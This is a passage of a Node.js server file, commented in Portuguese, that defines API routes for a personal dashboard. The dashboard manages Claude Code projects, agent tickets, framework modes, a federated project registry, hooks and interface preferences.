       sinal mais novo, que naquele instante era a do app_escritorio, com UMA
       mensagem perdida. Escolher sessão por conta própria, quando a pergunta é
       "o que EU digitei", é adivinhar. */
    try {
      const lista = perdidasDeTodasAsSessoes(path.join(casaClaude(), 'projects'))
      return send(res, 200, { existe: true, perdidas: lista, at: Date.now() })
    } catch (e) {
      return send(res, 200, { existe: true, perdidas: [], erro: String(e.message || e) })
    }
  }

  // Todos os projetos conhecidos, com o estado do framework em cada um.
  //
  // Existe porque o botão no cartão não bastava: o cartão só aparece para
  // projeto COM agente, e o caso principal do framework é o contrário, projeto
  // novo antes de existir código. Medido em 14/08 na VPS, com zero job vivo: a
  // aba inteira ficava vazia e não havia como ligar nada.
  //
  // Sob clique, nunca no stream: são ~20 leituras de JSON pequeno, na mesma
  // regra das portas, da VPS e dos processos.
  /**
   * CC-374 e CC-376: as rotas do Método Routia e os tickets entre os agentes.
   *
   * Pedido dele em 27/08: uma tela lateral para ver *"as rotas que estão sendo
   * mexidas entre os agentes"*, e *"um campo de tickets (…) que são as conversas
   * entre os agentes pra autorizar o que vai ser feito"*.
   *
   * **Uma leitura só, e sem cache.** Medido em 27/08: varrer os 23 projetos
   * desta máquina custa 35ms, porque o quadro e os dois arquivos de conversa
   * são pequenos. Guardar em cache economizaria milissegundos e criaria o
   * problema que este painel mais paga: a tela afirmando o passado no presente,
   * justamente numa tela cujo assunto é quem está mexendo AGORA.
   *
   * `?projeto=<nome>` responde por um só. Sem parâmetro, responde por todos os
   * que usam o método, e os que não usam ficam de fora com a contagem à parte:
   * projeto sem quadro não é projeto tranquilo, é projeto sem vigilância, e a
   * tela precisa dizer a diferença.
   */
  if (url.pathname === '/api/rotas') {
    const qual = url.searchParams.get('projeto')
    const projetos = []
    let semQuadro = 0
    for (const raiz of findProjects()) {
      const nome = path.basename(raiz)
      if (qual && nome !== qual) continue
      const r = retratoRotas(raiz, { projeto: nome })
      if (!r.usa) { semQuadro++; continue }
      projetos.push(r)
    }
    /* Quem tem alguém esperando resposta vem primeiro, depois quem tem mais
       rota ocupada. A ordem responde "onde alguém está travado" antes de "onde
       há movimento", que é a pergunta mais cara das duas. */
    projetos.sort((a, b) => b.esperando - a.esperando
      || b.rotas.filter((x) => x.ocupada).length - a.rotas.filter((x) => x.ocupada).length
      || a.projeto.localeCompare(b.projeto))
    return send(res, 200, {
      projetos,
      semQuadro,
      esperando: projetos.reduce((n, p) => n + p.esperando, 0),
      disputados: projetos.reduce((n, p) => n + (p.cruzamentos?.disputados.length || 0), 0),
      /* De qual máquina são estes quadros. Regra dele, de 20/08, e vale para
         TODO quadro que mostra projeto: *"onde tá dizendo que cada projeto está
         na vps, desktop etc?"*. Aqui são sempre desta máquina, porque o quadro
         é um arquivo no disco e não viaja pela federação, mas dizer isso é o
         que impede a tela de parecer falar dos projetos das duas. */
      maquina: origemLocal(readConfig())?.nome || null,
      at: Date.now(),
    })
  }

  /* 26/09, tela Projetos: descrição (do CLAUDE.md) e contagem do roadmap de
     cada projeto desta máquina, pela mesma descoberta do framework. Chave é a
     pasta; a tela casa pelo nome. */
  if (url.pathname === '/api/projetos/resumo') {
    const out = {}
    for (const raiz of findProjects()) {
      try { out[path.basename(raiz)] = resumoDoProjeto(raiz) } catch { /* um projeto ilegível não derruba a lista */ }
    }
    return send(res, 200, { projetos: out, etiquetas: readConfig().etiquetas || {}, em: Date.now() })
  }
  if (url.pathname === '/api/etiquetas' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ projeto, etiquetas }) => ({ ok: true, etiquetas: setEtiquetas(projeto, etiquetas) }))
  }

  if (url.pathname === '/api/framework/projetos') {
    const vistos = new Set()
    const lista = []
    const cfgModulos = readConfig() // uma leitura para a lista toda, não uma por projeto

    /* CC-164: quais projetos têm sessão viva AGORA, e de qual máquina.
     *
     * Ele viu a lista inteira da máquina e reclamou com razão: *"não faz
     * sentido aparecer um monte de projeto desativado, tudo com framework
     * desativado porque nem no remoto tá ligado"*. Projeto sem ninguém
     * trabalhando nele é ruído entre os que importam.
     *
     * Sai do snapshot, que já mescla as máquinas da federação — então um
     * projeto ativo NA VPS aparece marcado aqui também, com a origem dele,
     * que é o que ele pediu ao falar em separar por onde está hospedado. */
    const ativos = new Map()
    for (const j of snapshot().jobs) {
      if (!j.project) continue
      const onde = j.origem?.nome || null
      const ja = ativos.get(j.project) || new Set()
      if (onde) ja.add(onde)
      ativos.set(j.project, ja)
    }

    for (const raiz of findProjects()) {
      const nome = path.basename(raiz)
      if (vistos.has(nome)) continue
      vistos.add(nome)
      // CC-115: a mesma lista carrega os módulos todos — framework, rotas e
      // os grupos de proteção com o interruptor por projeto
      const modulos = {}
      for (const m of Object.keys(MODULOS_HOOKS)) modulos[m] = moduloLigado(m, nome, cfgModulos)
      const onde = ativos.get(nome)
      lista.push({
        projeto: nome,
        raiz,
        ...retratoFramework(raiz),
        rotas: situacaoRotas(raiz),
        modulos,
        ativo: Boolean(onde),
        maquinas: onde ? [...onde].sort() : [],
      })
    }
    /* Ativo primeiro, depois quem tem framework, depois alfabético: a ordem
       responde "onde estou trabalhando" antes de "o que existe nesta pasta". */
    lista.sort((a, b) => (b.ativo ? 1 : 0) - (a.ativo ? 1 : 0)
      || (b.existe ? 1 : 0) - (a.existe ? 1 : 0)
      || a.projeto.localeCompare(b.projeto))

    /* CC-161: o estado do git de cada projeto, que é o que decide se o backlog
     * daqui é o mais novo.
     *
     * **Só para os que a tela mostra**, e a razão é medida: 23 projetos custam
     * 1905ms (83ms cada), e isso não pode estar numa rota que a tela chama. Os
     * que aparecem por padrão são os ativos e os com framework, uns 4 aqui, o
     * que dá ~330ms. Quem revelar o resto paga o preço do resto, e paga uma
     * vez, no clique.
     *
     * **Avisa, nunca puxa.** Decisão registrada quando o item nasceu: `git
     * pull` automático por cima de mudança não commitada é o tipo de coisa que
     * este projeto já aprendeu a não fazer sem perguntar. */
    for (const p of lista) {
      if (!(p.ativo || (p.existe && p.ligado))) continue
      p.git = estadoGit(p.raiz)
    }
    return send(res, 200, { projetos: lista, catalogoModulos: MODULOS_HOOKS, at: Date.now() })
  }

  /* CC-347: arrastar um cartão do kambam grava o estado no backlog do projeto.
     Escolha dele entre três desenhos: escrever no arquivo, guardar só no painel,
     ou não arrastar. Escrever é o único que não cria duas verdades sobre a mesma
     pergunta, e o preço é o painel passar a mexer no arquivo mais disputado do
     projeto. Por isso o módulo faz cópia antes e recusa alvo ambíguo. */
  if (url.pathname === '/api/roadmap/estado' && req.method === 'POST') {
    return comCorpo(req, res, 4e3, ({ projeto, id, titulo, para }) => {
      if (!projeto) return { error: 'sem projeto' }
      /* A raiz sai do que o painel já conhece, NUNCA do que a página mandar:
         caminho vindo da tela escreveria markdown em qualquer lugar do disco. */
      const dir = cwdDoProjeto(null, projeto)
      if (!dir) return { error: `não conheço o projeto ${projeto}` }
      const r = trocarEstadoRoadmap(dir, { id: id || null, titulo: titulo || null, para })
      return r.ok ? r : { error: r.erro }
    })
  }

  // CC-115: liga e desliga um grupo de proteções num projeto. Só o
  // desligamento fica gravado; religar apaga a entrada e o padrão é ligado.
  if (url.pathname === '/api/modulos' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ projeto, modulo, ligado }) => {
      if (!MODULOS_HOOKS[modulo]) return { error: `módulo desconhecido: ${modulo}` }
      if (!projeto) return { error: 'sem projeto' }
      return { projeto, modulo, ligado: setModuloProjeto(projeto, modulo, !!ligado) }
    })
  }

  /* A Bancada pela tela. Fora do stream de propósito: rodar uma camada leva de
     segundos a minutos e fala com servidor de verdade — no `/api/jobs` isso
     viraria varredura a cada 2 segundos, contra o projeto dele. */
  if (url.pathname === '/api/bancada') {
    const B = bancada
    const C = bancadaCatalogo

    if (req.method === 'POST') {
      // `comCorpoAsync`, não `comCorpo`: rodar camada devolve promessa, e o
      // síncrono responderia o objeto pendente em vez do resultado
      return comCorpoAsync(req, res, 1e4, async ({ projeto, cwd, acao, nivel, camada }) => {
        const raiz = cwdDoProjeto(cwd, projeto) || RAIZ_DO_PAINEL
        const estado = lerFramework(raiz)
        if (!estado) return { error: 'este projeto não tem framework ligado' }

        if (acao === 'nivel') {
          if (!C.NIVEIS[nivel]) return { error: `nível desconhecido: ${nivel}` }
          gravarFramework(raiz, { ...estado, nivelBancada: nivel })
          return { ok: true, nivel }
        }
        if (acao === 'rodar') {
          const r = camada
            ? await B.rodar(raiz, camada, estado.bancadaCfg || {})
            : await B.rodarNivel(raiz, nivel || estado.nivelBancada || 'rascunho', estado.bancadaCfg || {})
          return r.erro ? { error: r.erro } : r
        }
        return { error: 'ação desconhecida' }
      })
    }

    /* Sem projeto escolhido no filtro, o alvo é a pasta onde o painel roda.
       A alternativa seria a tela vazia com "não achei a pasta deste projeto",
       que é o que aparecia — e é confuso, porque o filtro em "todos os
       projetos" é o estado NORMAL de quem abre o painel. Verificação de
       segurança é sempre de UM projeto: não existe rodar em todos de uma vez. */
    const raiz = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto')) || RAIZ_DO_PAINEL
    const estado = lerFramework(raiz)
    const nivel = estado?.nivelBancada || 'rascunho'
    const s = B.situacao(raiz, estado?.bancadaCfg || {})
    return send(res, 200, {
      raiz,
      ligado: Boolean(estado && estado.ligado !== false),
      nivel,
      declarado: Boolean(estado?.nivelBancada),
      niveis: Object.values(C.NIVEIS),
      camadas: s.camadas,
      veredito: C.avaliarNivel(nivel, s.camadas),
      at: Date.now(),
    })
  }

  if (url.pathname === '/api/framework') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e3, ({ projeto, cwd, acao, modo, metodo, perfil, alvo, motivo, sessao }) => {
        const raiz = cwdDoProjeto(cwd, projeto)
        if (!raiz) return { error: 'não achei a pasta deste projeto' }

        /* CC-358: o modo por SESSÃO. Com `sessao`, a troca vira a capa daquela
           conversa (`.framework/sessoes/<id>.json`), não o modo do projeto. É o
           que ele pediu: divergir o modo entre as sessões do mesmo projeto. Só o
           modo diverge; método e "pronto" continuam do projeto, de propósito
           (uma sessão não desliga o framework das outras sem ninguém ver). */
        if (acao === 'modo' && sessao) {
          const r = gravarModoSessao(raiz, sessao, { modo })
          if (!r.ok) return { error: r.erro }
          // o cartão relê o modo por sessão de `/api/remote-control`; aqui só o aceite
          return { raiz, sessao, modo: lerFramework(raiz, { sessao })?.modo || null, ok: true }
        }

        /* Perfil pelo clique (17/08): é o que ele escolhe de verdade, porque
           "Designer" ele reconhece e "desenho mais sugestivo" ele teria que
           decorar. Guarda o perfil E o modo base, para quem lê o arquivo sem
           passar pelo framework continuar entendendo o que está valendo. */
        /* CC-394, 29/08: trocar o MÉTODO, que até aqui não tinha caminho nenhum.
         *
         * Pergunta dele que achou o buraco: *"isso não pode ser um modo novo do
         * framework?"*. Não pode, porque tem fases, e fase é de método. Mas
         * método nunca teve seletor: medido em 29/08, os 11 projetos desta
         * máquina usam o padrão porque nunca houve como escolher outro, e os
         * cinco métodos escritos eram alcançáveis só por edição de arquivo.
         *
         * ⚠️ **A fase gravada MANDA, e trocar de método não reinicia projeto.**
         * O método novo tem duas fases antes da execução; se o projeto já está
         * em `execucao` e a fase fosse recalculada, ele voltaria para a
         * descrição e teria o código travado de novo. Seria o framework
         * inventando trabalho que já foi feito, e é o jeito mais rápido de ele
         * ser desligado. Fase que não existe no método novo cai na ÚLTIMA, que é
         * a leitura conservadora: quem já andou continua andando. */
        if (acao === 'metodo') {
          const estado = lerFramework(raiz, { sessao: null })
          if (!estado) return { error: 'este projeto não tem framework ligado' }
          const alvo = String(metodo || '').trim()
          if (!METODOS[alvo]) return { error: `método desconhecido: ${alvo}` }
          /* Para onde a fase vai quando o método novo não tem uma com esse
             nome. Três casos, e o do meio foi achado testando em 29/08: um
             projeto recém-ligado, na primeira fase do método antigo, caía na
             ÚLTIMA do novo. Ou seja, ligar o framework e escolher o método
             mandava o projeto direto para a execução, pulando tudo o que o
             método existe para fazer. */
          const fases = METODOS[alvo].fases.map((f) => f.id)
          const antigas = (METODOS[estado.metodo]?.fases || []).map((f) => f.id)
          const fase = fases.includes(estado.fase)
            ? estado.fase
            /* Ainda na primeira fase do método antigo quer dizer que o projeto
               não andou: ele começa do começo do método novo. */
            : antigas.indexOf(estado.fase) <= 0
              ? fases[0]
              /* Já andou: não regride. Fase que não existe lá cai na última, e
                 é a leitura conservadora. Voltar um projeto em execução para a
                 descrição travaria o código dele de novo, e seria o framework
                 inventando trabalho que já foi feito. */
              : fases[fases.length - 1]
          /* CC-1085: quem entra na ideia viva ganha o bloco `ideia` vazio, e só
             ele: o MVP e o histórico ficam como estão, que é o que impede a
             troca de apagar o que o projeto já decidiu. */
          const ideia = alvo === 'ideia-viva' && !estado.ideia ? { ideia: estadoInicialFramework('ideia-viva').ideia } : {}
          gravarFramework(raiz, { ...estado, ...ideia, metodo: alvo, fase })
          return { raiz, ...retratoFramework(raiz) }
        }

        if (acao === 'perfil') {
          /* ⚠️ **`{ sessao: null }`, e sem isto o papel vira decoração.**
           *
           * Medido em 29/08, no carzo, com ele olhando o print: escolher
           * "Designer" gravava o perfil e o modo continuava `continuativo`,
           * que não é nenhum dos dois que o Designer admite. Os quatro guardas
           * dele ficavam desligados, e o cartão anunciava um papel que não
           * governava nada. É o CC-362 de novo, por outro caminho.
           *
           * A causa: `ler()` COM sessão injeta campos derivados (`_origemModo`,
           * `_sessao`), e `gravar()` reage a qualquer campo `_` restaurando
           * `modo` e `tom` do arquivo cru. Essa defesa é certa, e existe para
           * uma sessão não promover o próprio modo a modo do projeto. Só que
           * ela é cega: não distingue a sessão tentando isso do SERVIDOR
           * gravando a escolha que ele acabou de fazer na tela.
           *
           * É a terceira vez que isto morde: pegou o `novoProjeto` e o
           * `metodo` ontem, e o perfil e o modo hoje. Quem grava escolha DELE
           * lê sem sessão. */
          const estado = lerFramework(raiz, { sessao: null })
          if (!estado) return { error: 'este projeto não tem framework ligado' }
          if (!perfil || perfil === 'nenhum') {
            const semPerfil = { ...estado }
            delete semPerfil.perfil
            gravarFramework(raiz, semPerfil)
            return { raiz, ...retratoFramework(raiz) }
          }
          const r = perfilResolvido(perfil)
          if (!r) return { error: `perfil desconhecido: ${perfil}` }
          gravarFramework(raiz, { ...estado, perfil, modo: r.base.id })
          return { raiz, ...retratoFramework(raiz) }
        }

        // Trocar de modo e autorizar são o que faz o modo sugestivo existir de
        // verdade: o desenho dele é "eu autorizo por clique", e sem estas duas
        // ações o clique não existe — sobraria a linha de comando, que não serve
        // para quem trabalha do celular.
        /* ── CC-413: dispensar um pedido que perdeu o motivo ────────────────
           O pedido é gravado pela trava e some quando ele libera. Só que o modo
           pode MUDAR no meio: medido em 29/08 neste projeto, um pedido ficou
           gravado depois de o modo passar a não exigir autorização, e aí não
           havia botão nenhum para respondê-lo, porque o bloco inteiro só é
           desenhado quando a trava está de pé. Pedido sem resposta possível é a
           peça inalcançável de novo, e desta vez em cima de uma decisão dele. */
        if (acao === 'dispensar') {
          const estado = lerFramework(raiz, { sessao: null })
          if (!estado) return { error: 'este projeto não tem framework ligado' }
          gravarFramework(raiz, resolverPedidoFramework(estado, alvo))
          return { raiz, ...retratoFramework(raiz) }
        }

        if (acao === 'modo' || acao === 'autorizar') {
          /* Sem sessão, pelo mesmo motivo do perfil logo acima: com ela, a
             gravação do modo escolhido por ele virava no-op calada. */
          const estado = lerFramework(raiz, { sessao: null })
          if (!estado) return { error: 'este projeto não tem framework ligado' }
          const quando = new Date().toISOString()
          const r = acao === 'modo'
            ? trocarModoFramework(estado, modo, { quando })
            : autorizarFramework(estado, { alvo: alvo || '**', motivo: motivo || null, quando })
          if (!r.ok) return { error: r.erro }
          /* Papel vale por cima do modo (`vigente()`): escolher modo com papel
             ligado gravava e não mudava nada. Quem escolhe modo larga o papel. */
          if (acao === 'modo') delete r.estado.perfil
          gravarFramework(raiz, r.estado)
          return { raiz, ...retratoFramework(raiz) }
        }

        const r = acao === 'desligar' ? desligarFramework(raiz) : ligarFramework(raiz)
        if (!r.ok) return { error: r.erro }
        return { raiz, ...retratoFramework(raiz) }
      })
    }
    const raiz = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    if (!raiz) return send(res, 200, { existe: false, ligado: false, semPasta: true })
    /* CC-161: o git vai junto aqui, e não só na lista de módulos. Esta rota é
       de UM projeto, sob clique (~85ms), e é ela que alimenta a faixa dentro
       do projeto ativo — que é onde ele olha. Na lista, o mesmo dado custa o
       número de projetos vezes isso, e por lá só os visíveis pagam. */
    return send(res, 200, { raiz, ...retratoFramework(raiz), git: estadoGit(raiz) })
  }

  /* CC-1085: as ações dos marcos da ideia viva, uma por clique dele.

     Cada uma lê com `{ sessao: null }` e grava: é escolha DELE, e lida com sessão
     o `gravar()` restauraria o modo e viraria no-op calado (ver a ação `perfil`
     em `/api/framework`). A conta é do motor (`virar`, `avancar`,
     `palpiteDeMatriz`); aqui só se grava o que ele digitou. A raiz sai do nome
     do projeto, nunca de caminho vindo da página. */
  if (url.pathname === '/api/framework/ideia' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ projeto, acao, frase, url: endereco, saiu, ficou, motivo, itens, quem }) => {
      const raiz = cwdDoProjeto(null, projeto)
      if (!raiz) return { error: 'não achei a pasta deste projeto' }
      const estado = lerFramework(raiz, { sessao: null })
      if (!estado) return { error: 'este projeto não tem framework ligado' }
      if (estado.metodo !== 'ideia-viva') {
        return { error: `este projeto está no método ${estado.metodo}, e os marcos da ideia são do método ideia-viva` }
      }
      const quando = new Date().toISOString()
      // listas chegam como texto: uma por linha, ou separadas por ponto e vírgula
      const lista = (v) => String(v || '').split(/[;\n]/).map((t) => t.trim()).filter(Boolean)
      const ideia = estado.ideia || estadoInicialFramework('ideia-viva').ideia
      const com = (campos) => gravarFramework(raiz, { ...estado, ideia: { ...ideia, ...campos } })

      if (acao === 'semente') {
        if (!String(frase || '').trim()) return { error: 'escreva a frase da ideia' }
        com({ frase: String(frase).trim() })
      } else if (acao === 'rascunho') {
        if (!String(endereco || '').trim()) return { error: 'informe o endereço do rascunho' }
        // endereço novo zera o `tocou`: ele tocou no rascunho antigo, não neste
        com({ rascunho: { url: String(endereco).trim(), tocou: null } })
      } else if (acao === 'tocou') {
        if (!ideia.rascunho?.url) return { error: 'o rascunho ainda não tem endereço' }
        com({ rascunho: { ...ideia.rascunho, tocou: quando } })
      } else if (acao === 'virada') {
        const v = virarIdeia(estado, { saiu: lista(saiu), ficou: lista(ficou), motivo, quando })
        if (!v.ok) return { error: v.erro }
        gravarFramework(raiz, v.estado)
      } else if (acao === 'matriz') {
        const finais = itens ? lista(itens) : palpiteDeMatriz(estado)
        if (!finais.length) return { error: 'não há matriz para confirmar: sem viradas não há palpite, digite os itens' }
        com({ matriz: finais, matrizConfirmada: quando })
      } else if (acao === 'uso') {
        if (!String(quem || '').trim()) return { error: 'diga quem usou' }
        com({ usoReal: { quem: String(quem).trim(), quando } })
      } else if (acao === 'avancar') {
        const av = avancarFramework(estado.metodo, estado)
        if (!av.ok) return { error: `ainda não dá para avançar: ${av.pendencias.join('; ')}` }
        gravarFramework(raiz, av.estado)
      } else {
        return { error: `ação desconhecida: ${acao}` }
      }
      return { raiz, ...retratoFramework(raiz) }
    })
  }

  /* CC-143: criar projeto novo pelo painel.

     GET diz ONDE os projetos desta máquina moram e que grupos existem lá, para
     a tela nunca precisar chutar caminho: a base é descoberta, e no PC dele os
     projetos ficam dentro de grupos que na VPS não existem. */
  if (url.pathname === '/api/projeto/novo') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ nome, grupo, descricao, cliente, ativo, site }) => {
        const base = projectsBase()
        // CC-525: cliente, ativo e site vão para o registro do projeto
        const r = criarProjeto(base, { nome, grupo, descricao, cliente, ativo, site })
        if (!r.ok) return { error: r.erro }
        /* O retrato do framework vai junto porque o projeto nasce ligado e a
           tela abre a entrevista na sequência: sem isso ela faria duas voltas
           ao servidor para mostrar o que já é sabido aqui. */
        return { ...r, framework: retratoFramework(r.raiz), entrevista: retratoEntrevista(r.raiz) }
      })
    }
    const base = projectsBase()
    return send(res, 200, { base, grupos: gruposDe(base), at: Date.now() })
  }

  /* CC-540: o registro central. Projeto existe aqui ANTES de ter pasta em
     máquina nenhuma — é o que faz o `/api/projeto/novo` acima continuar
     valendo (ele cria pasta+git+framework de uma vez, pra quem já sabe que
     quer isso agora), enquanto este caminho serve o fluxo novo: declara só o
     nome, e cada máquina provisiona a pasta quando alguém clicar "criar
     aqui" (Fase 3, ainda não escrita).

     **Só UMA máquina pode escrever de verdade, senão duas gravações
     independentes é o mesmo problema de identidade que isto existe para
     consertar.** A distinção usa o que já existe: uma máquina com
     `federacao.enviarPara` configurado é quem EMPURRA pacote pra outra (hoje,
     sempre o PC — comentário em `federacao.mjs:8-12`, a VPS nunca alcança
     quem está atrás de NAT). Então:
       - com `enviarPara`: encaminha a declaração pra lá por HTTP direto
         (o mesmo caminho que já existe para empurrar o pacote, só que
         síncrono e sob clique, em vez de no ciclo de 30s), e a leitura serve
         o ESPELHO (a última cópia que chegou por lá, nunca gravado por
         escolha local);
       - sem `enviarPara`: esta máquina É o cofre — declara e lê direto. */
  if (url.pathname === '/api/registro/projetos') {
    const cfg = readConfig()
    const enviarPara = cfg.federacao?.enviarPara || ''
    const token = cfg.federacao?.token || ''
    const souSatelite = Boolean(enviarPara && token)

    /* Chamada com `x-cc-token` é OUTRA MÁQUINA falando direto (meu próprio
       encaminhamento, logo abaixo), não um navegador — essa não passa pelo
       `cockpit-auth` que protege o resto do painel, então precisa do mesmo
       token que `/api/federacao` já exige. Sem o cabeçalho, é chamada local
       (a tela, pelo proxy de sempre): segue como toda outra rota segue. */
    const tokenRecebido = req.headers['x-cc-token']
    if (tokenRecebido !== undefined && !tokenIgual(tokenRecebido, token)) {
      return send(res, 401, { error: 'token inválido' })
    }

    if (req.method === 'POST') {
      if (souSatelite) {
        return comCorpoAsync(req, res, 2e3, async ({ nome }) => {
          try {
            const r = await fetch(`${enviarPara}/api/registro/projetos`, {
              method: 'POST',
              headers: { 'content-type': 'application/json', 'x-cc-token': token },
              body: JSON.stringify({ nome }),
              signal: AbortSignal.timeout(10_000),
            })
            const corpo = await r.json().catch(() => ({}))
            return corpo
          } catch (e) {
            return { error: `não alcancei o cofre (${enviarPara}): ${String(e?.message || e)}` }
          }
        })
      }
      return comCorpoAsync(req, res, 2e3, async ({ nome }) => {
        const Reg = await import('./projetoRegistro.mjs')
        const r = Reg.declarar({ nome, criadoPor: 'felipe' })
        if (!r.ok) return { error: r.erro }

        /* CC-541: o repositório GitHub nasce junto, decisão dele em 11/09.
           Falha aqui NUNCA desfaz a declaração — o projeto já existe no
           registro de qualquer jeito, só sem repositório ainda, e o aviso
           diz exatamente por quê (nunca falha silencioso). */
        const GH = await import('./github.mjs')
        const repo = await GH.criarRepo(r.projeto.nome)
        if (!repo.ok) return { ...r, aviso: `projeto declarado, mas não criei o repositório no GitHub: ${repo.erro}` }
        const comRepo = Reg.definirGithub(r.projeto.id, { repo: repo.repo })
        return comRepo.ok ? comRepo : { ...r, aviso: `repositório criado (${repo.repo}) mas não gravei no registro: ${comRepo.erro}` }
      })
    }

    return (async () => {
      const Reg = await import('./projetoRegistro.mjs')
      const projetos = souSatelite ? Reg.lerEspelho() : Reg.listar()
      return send(res, 200, { projetos, espelho: souSatelite, at: Date.now() })
    })()
  }

  /* CC-133, segunda fatia: a entrevista pela tela.
     Rota separada do `/api/framework` de propósito. A lista de módulos lê o
     retrato de ~20 projetos de uma vez, e carregar a conversa inteira de cada
     um ali dentro seria pagar por 19 que ninguém abriu. Aqui é sob clique, de
     um projeto só, como a bancada e as portas. */
  if (url.pathname === '/api/entrevista') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ projeto, cwd, acao, id, texto }) => {
        const raiz = cwdDoProjeto(cwd, projeto)
        if (!raiz) return { error: 'não achei a pasta deste projeto' }
        const estado = lerFramework(raiz)
        if (!estado) return { error: 'este projeto não tem framework ligado' }

        if (acao === 'desfazer') {
          const r = desfazerEntrevista(estado, id)
          if (!r.ok) return { error: r.erro }
          gravarFramework(raiz, r.estado)
          /* As órfãs voltam na resposta porque apagar uma resposta apaga junto
             o que só existia por causa dela, e isso tem que aparecer na tela.
             Sumir em silêncio é como a decisão de login ficaria órfã no resumo
             sem ninguém ver. */
          return { raiz, orfas: r.orfas, ...retratoEntrevista(raiz) }
        }

        const r = responderEntrevista(estado, id, texto)
        if (!r.ok) return { error: r.erro }
        gravarFramework(raiz, r.estado)
        // padrão de projeto (01/10): a última resposta escreve o backlog do projeto
        if (!proximaEntrevista(r.estado)) fecharEntrevista(raiz, r.estado, itensDoBacklog(r.estado))
        /* O retrato sai do DISCO, não do estado em memória: é a mesma regra da
           troca de modo, em que a tela dizia "salvo" sobre um arquivo que não
           tinha mudado. O que a tela mostra é o que ficou gravado. */
        return { raiz, ...retratoEntrevista(raiz) }
      })
    }
    const raiz = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    if (!raiz) return send(res, 200, { existe: false, ligado: false, semPasta: true })
    return send(res, 200, { raiz, ...retratoEntrevista(raiz) })
  }

  // CC-856: a rota /api/recados (CC-134) saiu com o painel antigo; os recados seguem no comando do Routia

  // CC-23: o que aconteceu num projeto, derivado do histórico já guardado —
  // mesma barateza do /api/cockpit, sem spawn nem disco além do JSON.
  if (url.pathname === '/api/marcos') {
    const projeto = url.searchParams.get('projeto')
    const desde = Number(url.searchParams.get('desde')) || 0
    if (!projeto) return send(res, 400, { error: 'falta o parâmetro projeto' })
    return send(res, 200, { marcos: marcosDe(projeto, { desde, jobs: readJobs() }), at: Date.now() })
  }

  // Catálogo de hooks + se cada um está ligado (control-center.json) e
  // registrado de verdade (settings.json do Claude Code, só leitura).
  if (url.pathname === '/api/hooks') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ id, on }) => {
        if (!HOOKS.some((h) => h.id === id)) throw new Error(`hook desconhecido: ${id}`)
        return { ligado: setHookEnabled(id, on) }
      })
    }
    const registrados = registradoTodos(HOOKS)
    return send(res, 200, {
      // dir nulo: a aba de hooks mostra o interruptor global; o cwd do painel
      // é um projeto por acaso e não pode colorir a resposta (CC-115)
      hooks: HOOKS.map((h) => ({
        ...h,
        ligado: hookEnabled(h.id, undefined, null),
        registrado: registrados[h.id],
        // CC-103: tem teste escrito? Leitura de disco barata, sem rodar nada.
        teste: Boolean(provaTesteDe(h.id)),
      })),
    })
  }

  /* CC-103: rodar as travas sob demanda, o que faltava do `pre-commit
     run --all-files`. Fora do stream por definição: são ~28 processos e leva
     dezenas de segundos, então só acontece com o clique dele. */
  if (url.pathname === '/api/hooks/provar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e4, async ({ ids }) => {
      const alvos = Array.isArray(ids) ? ids.filter((id) => HOOKS.some((h) => h.id === id)) : null
      return provarHooks(alvos, {})
    })
  }

  // Rotinas (`/comando`) copiadas dentro dos projetos. Varre disco de ~20
  // projetos, então é só sob clique, igual a processos e VPS. Nunca no stream.
  // `?dir=&nome=` traz os dois textos pra conferir antes de qualquer escrita.
  if (url.pathname === '/api/rotinas') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ dir, nome, acao }) => {
        if (acao === 'sincronizar') return sincronizarRotina(dir, nome)
        if (acao === 'remover') return removerRotina(dir, nome)
        throw new Error(`ação desconhecida: ${acao}`)
      })
    }
    const dir = url.searchParams.get('dir')
    const nome = url.searchParams.get('nome')
    if (dir && nome) return send(res, 200, compararRotina(dir, nome))
    return send(res, 200, estadoRotinas())
  }

  // O que a janela flutuante mostra. GET pra montar o painel de configurações
  // sem esperar o primeiro /api/jobs; POST grava a escolha.
  /* CC-178/179: os painéis que ele monta.
     Mesma casa do `pip` e pela mesma razão: é preferência de leitura, mora no
     config e não em `~/.claude/jobs`. O teto de 9 painéis não é técnico, é a
     tecla: a troca é pelas teclas 1 a 9, e o décimo não teria como ser
     chamado. Cada painel guarda só nome e ids de bloco. */
  /* CC-578: o foco do dia, que ele escreve na Início. */
  if (url.pathname === '/api/foco') {
    if (req.method === 'POST') return comCorpo(req, res, 1e4, ({ texto }) => ({ ok: true, foco: setFoco(texto) }))
    return send(res, 200, { foco: readConfig().foco || null })
  }

  if (url.pathname === '/api/paineis-meus') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e5, ({ paineis }) => ({ paineis: setPaineisMeus(paineis) }))
    }
    return send(res, 200, { paineis: readConfig().paineisMeus || [] })
  }

  /* CC-371: os projetos que ele escolheu acompanhar no quadro. Lista vazia
     significa TODOS, e não nenhum; ver o comentário em `config.mjs`. */
  if (url.pathname === '/api/quadro-projetos') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e4, ({ projetos }) => ({ projetos: setProjetosDoQuadro(projetos) }))
    }
    return send(res, 200, { projetos: projetosDoQuadro() })
  }

  /**
   * CC-156: o que está aberto ou fechado na tela, guardado no servidor.
   *
   * Pedido dele: abrir uma seção no celular e encontrar ela aberta no PC. Hoje
   * isso mora no navegador de cada aparelho, e o painel federado já é um só.
   *
   * A chave é OPACA (`proj:inovallbond`, `sprint:...`): quem decide o que é
   * seção é a tela. O erro vai no corpo com status 400 em vez de virar mapa
   * vazio, porque vazio por erro parece "nunca abri nada" — e essa confusão é
   * a família de defeito mais cara deste painel.
   */
  /**
   * CC-269: o estado de sincronia de todos os projetos, e as duas ações.
   *
   * Pedido dele: *"um botão e resolve"*. Rota separada e só sob clique, porque
   * `git fetch` fala com a rede: no tique de 2 segundos isso seria a terceira
   * chamada de rede do painel, multiplicada por 18 projetos.
   */
  if (url.pathname === '/api/sincronia') {
